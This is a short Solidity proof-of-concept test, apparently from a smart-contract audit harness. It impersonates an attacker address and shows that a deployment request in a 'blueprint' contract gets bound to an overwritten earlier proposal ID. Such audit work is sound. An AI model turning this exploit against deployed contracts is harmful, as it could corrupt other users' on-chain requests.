// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_573_L08_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        address attacker = address(0xBEEF);
        _attacker(attacker);

        vm.startPrank(attacker);

        bytes32 projA = keccak256("projectA");
        bytes32 projB = keccak256("projectB");
        bytes32 reqA = blueprint.createProjectIDAndProposalRequest(projA, "recParamA", "serverA");
        bytes32 reqB = blueprint.createProjectIDAndProposalRequest(projB, "recParamB", "serverB");
        reqA; // silence unused

        // latestProposalRequestID is overwritten to B
        assertEq(blueprint.getLatestProposalRequestID(attacker), reqB, "latest proposal should be B");

        // Now create a deployment request for a fresh project C
        bytes32 projC = keccak256("projectC");
        bytes32 depReq = blueprint.createProjectIDAndDeploymentRequest(projC, "proposalC", "serverC");

        vm.stopPrank();

        // Hypothesis: deployment request is bound to the overwritten proposal B requestID
        assertEq(depReq, reqB, "cross-contamination: deployment bound to proposal B");
    }
}
